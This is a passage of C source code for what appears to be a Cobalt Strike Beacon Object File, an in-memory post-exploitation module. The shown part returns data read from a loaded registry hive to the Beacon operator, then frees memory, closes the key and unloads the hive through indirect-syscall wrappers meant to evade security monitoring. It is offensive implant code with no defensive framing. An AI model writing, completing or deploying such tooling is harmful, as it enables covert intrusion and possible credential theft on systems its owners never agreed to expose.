            BeaconPrintf(CALLBACK_ERROR, "e5: 0x%08lx", (unsigned long)st);
            goto retr_done;
        }

        /* 6. Output payload data */
        {
            BOF_KVPI *info = (BOF_KVPI *)dataBuf;
            if (info->DataLength > 0 && info->DataLength <= 0x40000000u)
                BeaconOutput(CALLBACK_OUTPUT, (const char *)info->Data,
                             (int)info->DataLength);
            BeaconPrintf(CALLBACK_OUTPUT, "R %lu",
                         (unsigned long)info->DataLength);
        }

    retr_done:
        /* Free allocated buffer */
        if (dataBuf) {
            SIZE_T freeSz = 0;
            ISYSCALL4(&sc_fvm,
                (HANDLE)(LONG_PTR)-1,
                &dataBuf, &freeSz,
                BOF_MEM_RELEASE);
        }
        /* Close key and unload hive */
        if (hRoot) {
            ISYSCALL1(&sc_cl, hRoot);
            hRoot = NULL;
        }
        ISYSCALL2(&sc_uk, &regOa, 0);
        g_init = 0;
        return;
    }

    g_init = 0;

#endif /* _WIN64 */
}
